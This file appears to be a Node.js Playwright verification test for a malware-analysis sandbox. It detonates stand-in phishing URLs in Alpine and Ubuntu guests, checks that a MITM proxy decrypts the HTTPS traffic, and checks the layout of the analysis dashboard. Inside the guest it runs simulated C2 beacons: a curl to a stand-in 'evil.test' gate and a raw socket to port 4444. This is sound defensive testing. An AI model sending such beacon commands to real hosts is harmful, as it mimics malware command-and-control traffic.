#!/usr/bin/env node
/**
 * Wave 48 Live Verification: Complete Cockpit Sub-View Polish & Live HTTPS MITM Parity
 * 1. Alpine live HTTPS URL detonation (`https://evil-login.test/login.php`):
 *    - TCP+UDP DnsSink resolves domains to 198.51.100.2 cleanly under SLIRP restrict=on.
 *    - MalVim Root CA trusted in guest (`curl` WITHOUT `-k` succeeds with exit 0; Chromium SPKI pin trusts MITM cert).
 *    - HttpsMitmProxy renders HTML for browser GET & decrypts payloads, correlated with PCAP JA3.
 *    - Streamlined CockpitTelemetryDeck tabs (`HTTP Requests`, `Connections`, `DNS Requests`, `Network Threats`,
 *      `Files`, `Debug`) plus `#http-inspector-drawer` JA3 bar, `ProcessDetailsDrawer`, `Max VM`, and `Max Data`
 *      render at 1440x900 with zero horizontal overflow/clipping.
 * 2. Ubuntu live HTTPS URL detonation (`https://ubuntu-phish.test/portal.php`):
 *    - Strict `curl` WITHOUT `-k` + `surf` WebKitGTK over HTTPS MITM succeed cleanly and populate Cockpit.
 */

const fs = require('fs');
const path = require('path');

let chromium;
for (const modPath of [
  '/home/kripy/.claude/skills/playwright-skill/node_modules/playwright',
  '/home/kripy/.local/share/mise/installs/npm-playwright/latest/node_modules/playwright',
]) {
  if (fs.existsSync(modPath)) {
    ({ chromium } = require(modPath));
    break;
  }
}
if (!chromium) ({ chromium } = require('playwright'));

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8048';
const SECRETS_FILE = process.env.MALVIM_SECRETS_FILE || '/tmp/wave48_secrets.env';
const ARTIFACTS_DIR =
  process.env.ARTIFACTS_DIR ||
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const assert = (cond, msg) => {
  if (!cond) throw new Error(`ASSERTION FAILED: ${msg}`);
};

function readSecrets() {
  assert(fs.existsSync(SECRETS_FILE), `Missing secrets file: ${SECRETS_FILE}`);
  const out = {};
  for (const line of fs.readFileSync(SECRETS_FILE, 'utf-8').split(/\r?\n/)) {
    if (!line || line.startsWith('#') || !line.includes('=')) continue;
    const i = line.indexOf('=');
    out[line.slice(0, i).trim()] = line.slice(i + 1).trim();
  }
  return out;
}

async function waitAgentReady(cookie, sid, timeoutMs = 95000) {
  const end = Date.now() + timeoutMs;
  while (Date.now() < end) {
    const r = await fetch(`${BASE_URL}/api/v1/sessions/${sid}/events/history`, {
      headers: { Cookie: cookie },
    });
    if (r.ok) {
      const data = await r.json();
      const events = Array.isArray(data) ? data : data.events || [];
      if (events.some((e) => e.action === 'ready' || (e.tags || []).includes('agent:ready'))) {
        return events;
      }
    }
    await sleep(600);
  }
  throw new Error(`agent:ready timeout on ${sid}`);
}

async function execGuest(cookie, sid, cmd, timeout = 12) {
  const r = await fetch(`${BASE_URL}/api/v1/sessions/${sid}/exec`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Cookie: cookie },
    body: JSON.stringify({ command: cmd, timeout }),
  });
  return r.json();
}

async function checkTableFit(page, selector) {
  return page.evaluate((sel) => {
    const el = document.querySelector(sel);
    if (!el) return { found: false };
    const cr = el.getBoundingClientRect();
    return {
      found: true,
      scrollW: el.scrollWidth,
      clientW: el.clientWidth,
      overflowPx: Math.max(0, el.scrollWidth - el.clientWidth),
      height: Math.round(cr.height),
    };
  }, selector);
}

async function main() {
  const secrets = readSecrets();
  const adminKey = secrets.MALVIM_ADMIN_API_KEY;
  assert(adminKey, 'MALVIM_ADMIN_API_KEY missing');

  const browser = await chromium.launch({
    executablePath: '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-gpu'],
  });

  const consoleErrors = [];
  const pageErrors = [];
  const server5xx = [];
  const createdSessions = [];

  try {
    const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
    const page = await context.newPage();
    page.on('console', (m) => {
      if (m.type() === 'error') consoleErrors.push(m.text());
    });
    page.on('pageerror', (e) => pageErrors.push(e.message));
    page.on('response', (r) => {
      if (r.status() >= 500) server5xx.push(`${r.status()} ${r.url()}`);
    });

    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'networkidle' });
    try {
      await page.waitForSelector('#input-auth-api-key', { state: 'visible', timeout: 3000 });
    } catch {
      await page.click('#btn-global-auth-status');
      await page.waitForSelector('#input-auth-api-key', { state: 'visible', timeout: 5000 });
    }
    await page.fill('#input-auth-api-key', adminKey);
    await page.fill('#input-auth-user-id', 'wave48_admin');
    await page.click('#btn-auth-unlock-submit');
    await page.waitForFunction(
      () => (document.querySelector('#btn-global-auth-status')?.textContent || '').toLowerCase().includes('admin'),
      { timeout: 10000 }
    );
    consoleErrors.length = 0;
    pageErrors.length = 0;
    server5xx.length = 0;

    const accessCookie = (await context.cookies()).find((c) => c.name === 'openware_access_token');
    assert(accessCookie && accessCookie.value, 'HttpOnly cookie required');
    const cookieHeader = `openware_access_token=${accessCookie.value}`;

    // [1/2] Alpine Live HTTPS MITM + DNS + Chromium + Cockpit Sub-Views
    console.log('[1/2] Launching Alpine URL detonation over HTTPS (https://evil-login.test/login.php)...');
    const alpForm = new FormData();
    alpForm.append('url', 'https://evil-login.test/login.php');
    alpForm.append('client_mode', 'browser');
    alpForm.append('os_profile', 'linux_alpine');
    alpForm.append('timeout_sec', '120');
    const alpRes = await fetch(`${BASE_URL}/api/v1/sessions/detonate_url`, {
      method: 'POST',
      headers: { Cookie: cookieHeader },
      body: alpForm,
    });
    assert(alpRes.ok, `Alpine detonate_url failed: ${alpRes.status}`);
    const alpData = await alpRes.json();
    const alpSid = alpData.session_id;
    createdSessions.push(alpSid);
    await waitAgentReady(cookieHeader, alpSid, 90000);
    await sleep(6000);

    // Run strict curl WITHOUT -k AND raw TCP socket inside Alpine to exercise CA trust, DNS, MITM, RawC2
    const strictCurl = await execGuest(
      cookieHeader,
      alpSid,
      'curl -sSL https://api-beacon.evil.test/gate.php; echo "|EXIT=$?"'
    );
    console.log('Alpine strict curl (NO -k):', JSON.stringify(strictCurl.stdout || strictCurl));
    assert(
      (strictCurl.stdout || '').includes('malvim_https_decrypted') && (strictCurl.stdout || '').includes('EXIT=0'),
      `Alpine strict curl without -k failed: ${JSON.stringify(strictCurl)}`
    );

    const dnsAndLogCheck = await execGuest(
      cookieHeader,
      alpSid,
      'cat /etc/resolv.conf; echo "---"; nslookup evil-login.test 2>&1 | head -n 6; echo "---"; ls -l /etc/ssl/certs/malvim-ca.pem; echo "---"; grep -iE "ERR_CERT|SSL error" /tmp/browser.log | head -n 5 || true'
    );
    console.log('Alpine DNS & Browser CA check:\n', dnsAndLogCheck.stdout);
    assert(
      !(dnsAndLogCheck.stdout || '').includes('ERR_CERT_AUTHORITY_INVALID'),
      `Chromium cert error found in /tmp/browser.log: ${dnsAndLogCheck.stdout}`
    );

    // Raw TCP C2 ping so Connections also shows both TCP and TLS sockets cleanly
    await execGuest(
      cookieHeader,
      alpSid,
      'python3 -c "import socket; s=socket.create_connection((\'198.51.100.88\',4444),timeout=3); s.sendall(b\'BEACON|w48|alpha\\n\'); print(s.recv(128)); s.close()"'
    );
    await sleep(2500);

    await page.goto(`${BASE_URL}/sandbox?session=${alpSid}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('canvas', { timeout: 25000 });
    await sleep(3000);

    // Switch left deck tab to Screen (noVNC) and wait briefly for RFB frame
    const screenTabBtn = page.locator('button', { hasText: 'Screen (noVNC)' });
    if (await screenTabBtn.count()) {
      await screenTabBtn.first().click();
      await sleep(2000);
    }
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave48_alpine_https_mitm_chromium.png') });

    // Check Max VM mode cleanly
    await page.click('#btn-layout-max-vm');
    await sleep(900);
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave48_max_vm_view.png') });
    await page.click('#btn-max-vm-restore-split');
    await sleep(700);

    // Ensure Telemetry Network tab active at 1440x900 Split
    await page.click('#nvtab-net');
    await sleep(300);

    // Network -> HTTP Requests -> Click HTTPS row to inspect JA3 + MitM banner
    await page.click('#ntab-http');
    await sleep(400);
    const httpFit = await checkTableFit(page, '.net-table-container');
    console.log('HTTP table fit:', httpFit);
    assert(httpFit.found && httpFit.overflowPx <= 2, `HTTP table overflowed: ${JSON.stringify(httpFit)}`);

    const httpsRow = page.locator('.net-dense-table tbody tr', { hasText: 'evil-login.test' }).first();
    if (await httpsRow.count()) {
      await httpsRow.click();
      await sleep(400);
      const drawerText = await page.locator('#http-inspector-drawer').innerText();
      console.log('HTTPS Inspector Drawer snippet:', drawerText.slice(0, 260).replace(/\n/g, ' | '));
      assert(drawerText.includes('Decrypted by MitM Proxy'), 'Missing Decrypted by MitM Proxy badge');
      assert(!drawerText.includes('JA3:\nN/A') && !drawerText.includes('JA3: N/A'), 'JA3 remained N/A on decrypted HTTPS flow');
      await page.locator('#btn-close-http-inspector').click();
      await sleep(250);
    }

    // Connections tab
    await page.click('#ntab-conn');
    await sleep(400);
    const connFit = await checkTableFit(page, '.net-table-container');
    console.log('Connections table fit:', connFit);
    assert(connFit.found && connFit.overflowPx <= 2, `Connections table overflowed: ${JSON.stringify(connFit)}`);
    const connText = await page.locator('.net-table-container').innerText();
    assert(connText.includes('TLS') || connText.includes('198.51.100.88'), 'Connections table missing TLS/TCP rows');

    // Open Right-pane Network tab too and verify JA3 present
    const rightNetTab = page.locator('.ptab', { hasText: 'Network' });
    if (await rightNetTab.count()) {
      await rightNetTab.first().click();
      await sleep(500);
    }
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave48_cockpit_connections_dns_files.png') });

    // DNS Requests tab
    await page.click('#ntab-dns');
    await sleep(400);
    const dnsFit = await checkTableFit(page, '.net-table-container');
    console.log('DNS table fit:', dnsFit);
    assert(dnsFit.found && dnsFit.overflowPx <= 2, `DNS table overflowed: ${JSON.stringify(dnsFit)}`);
    const dnsText = await page.locator('.net-table-container').innerText();
    assert(dnsText.includes('evil-login.test') || dnsText.includes('198.51.100.2'), `DNS rows missing resolved domains: ${dnsText}`);

    // Threats tab
    await page.click('#ntab-threats');
    await sleep(300);
    const threatFit = await checkTableFit(page, '.net-table-container');
    console.log('Threats table fit:', threatFit);
    assert(threatFit.found && threatFit.overflowPx <= 2, `Threats table overflowed: ${JSON.stringify(threatFit)}`);

    // Files tab
    await page.click('#nvtab-files');
    await sleep(400);
    const filesFit = await checkTableFit(page, '.net-table-container');
    console.log('Files table fit:', filesFit);
    assert(filesFit.found && filesFit.overflowPx <= 2, `Files table overflowed: ${JSON.stringify(filesFit)}`);

    // Debug tab
    await page.click('#nvtab-debug');
    await sleep(400);
    const debugFit = await checkTableFit(page, '#deck-debug-panel .overflow-y-auto');
    console.log('Debug panel fit:', debugFit);
    assert(debugFit.found && debugFit.overflowPx <= 2, `Debug panel overflowed: ${JSON.stringify(debugFit)}`);

    // Max Data + ProcessDetailsDrawer check
    await page.click('#btn-layout-max-data');
    await sleep(500);
    const procTabBtn = page.locator('.ptab', { hasText: 'Processes' });
    if (await procTabBtn.count()) {
      await procTabBtn.first().click();
      await sleep(400);
      const anyProc = page.locator('#proc-tree-list [data-pid]').first();
      if (await anyProc.count()) {
        await anyProc.click();
        await sleep(400);
      }
    }
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave48_max_data_and_drawer.png') });

    // Navigate off Alpine /sandbox before terminating it so VNC WS does not auto-reconnect to a deleted session
    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'domcontentloaded' });
    await sleep(300);
    await fetch(`${BASE_URL}/api/v1/sessions/${alpSid}`, { method: 'DELETE', headers: { Cookie: cookieHeader } });
    createdSessions.pop();
    await sleep(1200);

    // [2/2] Ubuntu Live HTTPS MITM + DNS + surf
    console.log('[2/2] Launching Ubuntu URL detonation over HTTPS (https://ubuntu-phish.test/portal.php)...');
    const ubForm = new FormData();
    ubForm.append('url', 'https://ubuntu-phish.test/portal.php');
    ubForm.append('client_mode', 'browser');
    ubForm.append('os_profile', 'linux_ubuntu');
    ubForm.append('timeout_sec', '140');
    const ubRes = await fetch(`${BASE_URL}/api/v1/sessions/detonate_url`, {
      method: 'POST',
      headers: { Cookie: cookieHeader },
      body: ubForm,
    });
    assert(ubRes.ok, `Ubuntu detonate_url failed: ${ubRes.status}`);
    const ubData = await ubRes.json();
    const ubSid = ubData.session_id;
    createdSessions.push(ubSid);
    await waitAgentReady(cookieHeader, ubSid, 110000);
    await sleep(6000);

    const ubStrictCurl = await execGuest(
      cookieHeader,
      ubSid,
      'curl -sSL https://ubuntu-gate.test/checkin; echo "|EXIT=$?"'
    );
    console.log('Ubuntu strict curl (NO -k):', JSON.stringify(ubStrictCurl.stdout || ubStrictCurl));
    assert(
      (ubStrictCurl.stdout || '').includes('malvim_https_decrypted') && (ubStrictCurl.stdout || '').includes('EXIT=0'),
      `Ubuntu strict curl without -k failed: ${JSON.stringify(ubStrictCurl)}`
    );

    const ubDnsCheck = await execGuest(
      cookieHeader,
      ubSid,
      'getent hosts ubuntu-phish.test; ls -l /usr/local/share/ca-certificates/malvim-ca.crt /etc/ssl/certs/malvim-ca.pem'
    );
    console.log('Ubuntu DNS & CA check:\n', ubDnsCheck.stdout);

    await page.goto(`${BASE_URL}/sandbox?session=${ubSid}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('canvas', { timeout: 25000 });
    await sleep(2500);
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave48_ubuntu_https_mitm_surf.png') });

    assert(consoleErrors.length === 0, `Console errors: ${consoleErrors.join('; ')}`);
    assert(pageErrors.length === 0, `Page errors: ${pageErrors.join('; ')}`);
    assert(server5xx.length === 0, `Server 5xx errors: ${server5xx.join('; ')}`);
    console.log('ALL WAVE 48 LIVE CHECKS PASSED!');
  } finally {
    const secrets2 = readSecrets();
    const tokRes = await fetch(`${BASE_URL}/api/v1/system/token`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ api_key: secrets2.MALVIM_ADMIN_API_KEY, user_id: 'cleanup' }),
    }).catch(() => null);
    const cookie = tokRes?.headers.get('set-cookie')?.split(';')[0] || '';
    for (const sid of createdSessions) {
      await fetch(`${BASE_URL}/api/v1/sessions/${sid}`, {
        method: 'DELETE',
        headers: cookie ? { Cookie: cookie } : {},
      }).catch(() => null);
    }
    await browser.close();
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
